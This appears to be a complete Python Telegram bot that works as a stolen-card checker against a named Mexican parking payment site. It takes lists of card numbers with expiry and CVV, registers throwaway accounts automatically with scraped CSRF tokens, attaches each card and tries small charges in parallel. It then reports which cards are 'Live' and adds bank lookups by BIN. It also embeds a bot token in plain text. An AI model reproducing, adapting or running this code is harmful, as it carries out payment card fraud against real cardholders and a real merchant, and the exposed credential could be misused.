import logging
import random
import re
import string
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import unquote

import requests
import telebot
from bs4 import BeautifulSoup

# --- CONFIGURACIÓN FINAL PARK INDE ---
BOT_TOKEN = "8683769348:AAHfqc_ZRJj_tfALTGt3uMBDoiZeuoYK-OY"
DOMAIN = "https://park.inde.com.mx"
MAX_WORKERS = 5
POOL_SIZE = 10

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)

BIN_PREFIXES = {
    "557910": "BANCO SANTANDER MEXICO DEBIT 🇲🇽",
    "520416": "BANCO SANTANDER MEXICO 🇲🇽",
    "415231": "BBVA MEXICO DEBIT 🇲🇽",
    "491566": "BBVA MEXICO CREDIT 🇲🇽",
    "526794": "BANORTE MEXICO 🇲🇽",
    "476696": "BANORTE MEXICO 🇲🇽",
    "549113": "CITIBANAMEX MEXICO 🇲🇽",
    "402762": "CITIBANAMEX MEXICO 🇲🇽",
    "518534": "SCOTIABANK MEXICO 🇲🇽",
    "449854": "HSBC MEXICO 🇲🇽",
    "521052": "NU MEXICO CREDIT 🇲🇽",
    "530691": "NU MEXICO CREDIT 🇲🇽",
    "557907": "SPIN BY OXXO DEBIT 🇲🇽",
}


def detectar_banco_por_bin(tarjeta_raw):
    digitos = re.sub(r"\D", "", str(tarjeta_raw or ""))
    if len(digitos) < 6:
        return "BANCO NO IDENTIFICADO 🇲🇽"

    for longitud in (8, 6):
        prefijo = digitos[:longitud]
        if prefijo in BIN_PREFIXES:
            return BIN_PREFIXES[prefijo]

    if digitos.startswith("4"):
        return "VISA CARD 🇲🇽"
    if digitos[:2] in ("51", "52", "53", "54", "55") or (
        len(digitos) >= 4 and 2221 <= int(digitos[:4]) <= 2720
    ):
        return "MASTERCARD 🇲🇽"
    if digitos.startswith(("34", "37")):
        return "AMERICAN EXPRESS 🇲🇽"

    return "BANCO NO IDENTIFICADO 🇲🇽"


class ParkINDEMassBot:
    def __init__(self, pool_size=POOL_SIZE):
        self.pool = []
        self.pool_size = pool_size
        self._lock = threading.Lock()
        self._init_pool()

    def _crear_sesion(self, idx):
        s = requests.Session()
        s.headers.update(
            {
                "User-Agent": (
                    "Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36"
                )
            }
        )
        try:
            s.get(DOMAIN, timeout=15)
        except Exception:
            pass
        return {
            "idx": idx,
            "sesion": s,
            "lastuse": time.time(),
        }

    def _init_pool(self):
        with self._lock:
            self.pool = [self._crear_sesion(i) for i in range(self.pool_size)]

    def _next_acct(self):
        with self._lock:
            if not self.pool:
                self.pool.append(self._crear_sesion(random.randint(100, 9999)))
            self.pool.sort(key=lambda k: k["lastuse"])
            acc = self.pool.pop(0)
            acc["lastuse"] = time.time()
            return acc

    def _release_acct(self, acc, reset=False):
        if not acc:
            return
        with self._lock:
            if reset:
                acc = self._crear_sesion(acc.get("idx", 0))
            acc["lastuse"] = time.time()
            self.pool.append(acc)

    def _gen_random_data(self):
        chars = string.ascii_lowercase + string.digits
        sufijo = "".join(random.choice(chars) for _ in range(8))
        password = f"Pass#{random.randint(1000, 9999)}aB"
        return {
            "email": f"{sufijo}@gmail.com",
            "nombre": f"Usuario {random.randint(1000, 9999)}",
            "password": password,
        }

    def _get_csrf(self, sesion, html_bytes):
        xsrf = sesion.cookies.get("XSRF-TOKEN", "")
        if xsrf:
            return unquote(xsrf)
        soup = BeautifulSoup(
            html_bytes.decode("utf-8", errors="ignore"), "html.parser"
        )
        for attr in ("_csrfToken", "csrf-token", "csrf_token", "_token"):
            meta = soup.find("meta", {"name": attr})
            if meta and meta.get("content"):
                return meta["content"]
            inp = soup.find("input", {"name": attr})
            if inp and inp.get("value"):
                return inp["value"]
        return ""

    def charge_card_via_web_flow(self, carta, mes, ano, cvv, importe=50):
        acct = self._next_acct()
        banco = detectar_banco_por_bin(carta)
        ult4 = carta[-4:] if len(carta) >= 4 else "?"
        reset_sesion = False

        if not acct:
            return {
                "estado_oper": "failed",
                "mensaje_servicio": "Sin sesión disponible",
                "tiempo_real_duran": 0.0,
                "tarjetacuatro": ult4,
                "monto": importe,
                "banco": banco,
            }

        sesion = acct["sesion"]
        ini_tiempo = time.time()
        status = "failed"
        rep_msg = ""
        payment_method_id = None

        try:
            data_cuenta = self._gen_random_data()

            # 1. REGISTRO / LOGIN DE CUENTA NUEVA
            resp_reg = sesion.get(f"{DOMAIN}/register", timeout=15)
            csrf_reg = self._get_csrf(sesion, resp_reg.content)
            payload_reg = {
                "_token": csrf_reg,
                "_csrfToken": csrf_reg,
                "name": data_cuenta["nombre"],
                "email": data_cuenta["email"],
                "password": data_cuenta["password"],
                "password_confirmation": data_cuenta["password"],
                "terms": True,
            }
            headers_base = {
                "X-Requested-With": "XMLHttpRequest",
                "X-XSRF-TOKEN": csrf_reg,
                "Referer": f"{DOMAIN}/register",
            }
            r_reg = sesion.post(
                f"{DOMAIN}/register",
                json=payload_reg,
                headers=headers_base,
                timeout=15,
                allow_redirects=True,
            )
            if r_reg.status_code >= 400:
                reset_sesion = True
                rep_msg = f"Fallo en registro/login (HTTP {r_reg.status_code})"
                raise RuntimeError(rep_msg)

            # 2. ASOCIAR TARJETA Y OBTENER payment_method_id
            resp_agregar = sesion.get(f"{DOMAIN}/payment-method/create", timeout=15)
            csrf_add = self._get_csrf(sesion, resp_agregar.content)

            params_tarjeta = {
                "_token": csrf_add,
                "_csrfToken": csrf_add,
                "nombreTarjeta": data_cuenta["nombre"],
                "tipoTarjeta": "CARDS",
                "num": re.sub(r"\D", "", str(carta)),
                "mesExpiracion": int(str(mes).strip()),
                "anoExpiracion": str(ano).strip()[-2:].zfill(2),
                "codigoCVV": str(cvv).strip(),
                "descripcion": "Cliente Nuevo",
            }
            headers_add = {
                "X-Requested-With": "XMLHttpRequest",
                "X-XSRF-TOKEN": csrf_add,
                "Referer": f"{DOMAIN}/payment-method/create",
            }
            r_tarjeta = sesion.post(
                f"{DOMAIN}/payment-method",
                json=params_tarjeta,
                headers=headers_add,
                timeout=15,
            )
            logger.info(
                "POST /payment-method -> %s | %s",
                r_tarjeta.status_code,
                r_tarjeta.text[:140].replace("\n", " "),
            )

            try:
                resp_json = r_tarjeta.json()
                if isinstance(resp_json, dict):
                    payment_method_id = resp_json.get("id") or (
                        resp_json.get("data", {}).get("id")
                        if isinstance(resp_json.get("data"), dict)
                        else None
                    )
            except Exception:
                payment_method_id = None

            if r_tarjeta.status_code >= 400 or not payment_method_id:
                status = "failed"
                rep_msg = (
                    f"No se obtuvo payment_method_id (HTTP {r_tarjeta.status_code})"
                )
            elif importe == 0:
                status = "success"
                rep_msg = f"TARJETA ASOCIADA ({payment_method_id})"
            else:
                # 3. CARGA DE SALDO CON TOKEN VIGENTE Y payment_method_id
                resp_balance_page = sesion.get(f"{DOMAIN}/balance", timeout=15)
                csrf_final = self._get_csrf(sesion, resp_balance_page.content) or csrf_add

                body_cargo = {
                    "_token": csrf_final,
                    "_csrfToken": csrf_final,
                    "amount": importe,
                    "valorMontaRecarga": str(importe),
                    "recargaSeleccion": "personalizada",
                    "payment_method_id": payment_method_id,
                }
                headers_cargo = {
                    "X-Requested-With": "XMLHttpRequest",
                    "X-XSRF-TOKEN": csrf_final,
                    "Referer": f"{DOMAIN}/balance",
                }
                r_resul = sesion.post(
                    f"{DOMAIN}/balance",
                    json=body_cargo,
                    headers=headers_cargo,
                    timeout=15,
                )
                logger.info(
                    "POST /balance -> %s | %s",
                    r_resul.status_code,
                    r_resul.text[:140].replace("\n", " "),
                )

                texto_bajo = r_resul.text.lower()
                if r_resul.status_code == 200 and (
                    "exitoso" in texto_bajo
                    or "confirma" in texto_bajo
                    or "success" in texto_bajo
                ):
                    status = "success"
                    rep_msg = "Pago confirmado por sistema"
                elif "error" in texto_bajo or r_resul.status_code >= 400:
                    status = "failed"
                    rep_msg = r_resul.text[:150] or f"Error HTTP {r_resul.status_code}"
                else:
                    status = "unknown"
                    rep_msg = (
                        "Estado no claro"
                        if len(r_resul.text.strip()) < 10
                        else r_resul.text.strip()[:100]
                    )

        except Exception as exep:
            status = "failed"
            rep_msg = f"{rep_msg or str(exep)}, falló el escaneo"
        finally:
            self._release_acct(acct, reset=reset_sesion)

        duracion_segundos = round(time.time() - ini_tiempo, 2)
        return {
            "estado_oper": status,
            "mensaje_servicio": rep_msg,
            "tiempo_real_duran": duracion_segundos,
            "tarjetacuatro": ult4,
            "monto": importe,
            "banco": banco,
        }

    def proc_arch(self, txt_cuerpo_raw, amount):
        ls_respuestas = []
        lista_cartas = txt_cuerpo_raw.strip().splitlines()
        fvs_mapa = {}

        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as exec_pool:
            for linea in [f.strip() for f in lista_cartas if f.strip()]:
                fParts = linea.split("|") if "|" in linea else linea.split(",")
                if len(fParts) < 4:
                    continue

                fc_num, fme, larye, cvc = [p.strip() for p in fParts[:4]]
                futuro = exec_pool.submit(
                    self.charge_card_via_web_flow,
                    fc_num,
                    fme,
                    larye,
                    cvc,
                    amount,
                )
                fvs_mapa[futuro] = linea

            for trabajo_completado in as_completed(fvs_mapa.keys()):
                fila_info = fvs_mapa.get(trabajo_completado)
                resultado_objeto = trabajo_completado.result()
                registro_finalizado = dict(resultado_objeto, origLine=fila_info)
                ls_respuestas.append(registro_finalizado)

        return ls_respuestas


######################################################################
################## LÓGICA EXTERNA PARA TELEGRAM ####################

app_telebot = telebot.TeleBot(BOT_TOKEN)
gestor_global = ParkINDEMassBot()


def construir_salida_grafica(detalles_generales, etiqueta_origen):
    estado = detalles_generales.get("estado_oper", "failed")
    if estado == "success":
        emoji = "🟢"
        status_text = "CHARGED SUCCESS"
    elif estado == "failed":
        emoji = "🔴"
        status_text = "CHARGED FAILED"
    else:
        emoji = "🟡"
        status_text = "PENDING"

    mensaje_op = detalles_generales.get("mensaje_servicio", "").replace('"', "")
    tiempo = detalles_generales.get("tiempo_real_duran", "?")
    monto = detalles_generales.get("monto", 50)
    banco = detalles_generales.get("banco") or detectar_banco_por_bin(
        etiqueta_origen
    )

    return f"""{emoji} TRANSACCIÓN · {status_text}
━━━━━━━━━━━━━━━━━━━━━━

💳 Tarjeta: {etiqueta_origen}
💰 Importe: ${monto} MXN
🏦 Banco: {banco}
🌐 Gateway: INDE
⏰ Tiempo: {tiempo} s
📡 Estado: {estado.upper()}
📇 Respuesta: {mensaje_op}

━━━━━━━━━━━━━━━━━━━━━━
   🗯 G.T.A THE FATHERBOT 🗯"""


@app_telebot.message_handler(commands=["start"])
def saludarInicio(message):
    markup = telebot.types.ReplyKeyboardMarkup(
        resize_keyboard=True, row_width=2
    )
    btn_auth = telebot.types.KeyboardButton("🔑 AUTH (Asociar)")
    btn_20 = telebot.types.KeyboardButton("💰 $20 MXN")
    btn_50 = telebot.types.KeyboardButton("💰 $50 MXN")
    btn_100 = telebot.types.KeyboardButton("💰 $100 MXN")
    btn_200 = telebot.types.KeyboardButton("💰 $200 MXN")
    markup.add(btn_auth, btn_20, btn_50, btn_100, btn_200)
    app_telebot.reply_to(
        message, "Selecciona una opción:", reply_markup=markup
    )


@app_telebot.message_handler(
    func=lambda msg: msg.text
    and msg.text
    in [
        "🔑 AUTH (Asociar)",
        "💰 $20 MXN",
        "💰 $50 MXN",
        "💰 $100 MXN",
        "💰 $200 MXN",
    ]
)
def handle_buttons(message):
    amount_map = {
        "🔑 AUTH (Asociar)": 0,
        "💰 $20 MXN": 20,
        "💰 $50 MXN": 50,
        "💰 $100 MXN": 100,
        "💰 $200 MXN": 200,
    }
    selected_amount = amount_map.get(message.text, 50)

    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o el texto con las tarjetas para {'asociar (AUTH)' if selected_amount == 0 else f'cargar ${selected_amount} MXN'}.",
    )
    app_telebot.next_step_handler(
        message, lambda m: process_cards(m, selected_amount)
    )


def process_cards(message, amount):
    content = message.text or ""
    if message.document:
        file_info = app_telebot.get_file(message.document.file_id)
        downloaded_file = app_telebot.download_file(file_info.file_path)
        content = downloaded_file.decode("utf-8", errors="ignore")

    lineas = [l for l in content.splitlines() if l.strip()]
    app_telebot.send_message(
        message.chat.id, f"Procesando {len(lineas)} tarjetas... ⏳"
    )

    resultados = gestor_global.proc_arch(content, amount)
    succ = sum(1 for r in resultados if r["estado_oper"] == "success")

    for res in resultados:
        output_text = construir_salida_grafica(res, res.get("origLine", ""))
        app_telebot.send_message(message.chat.id, output_text)

    app_telebot.send_message(
        message.chat.id,
        f"""📊 REPORTE FINAL · INDE · CHARGED ${amount} MXN
✅ Live: {succ} ❌ Dead: {len(resultados) - succ} 👤 User: CERVANDO PRIORIDAD 1 C.D.P.S (CDPS009) 🗯 G.T.A THE FATHERBOT 🗯""",
    )


if __name__ == "__main__":
    app_telebot.polling(none_stop=True)
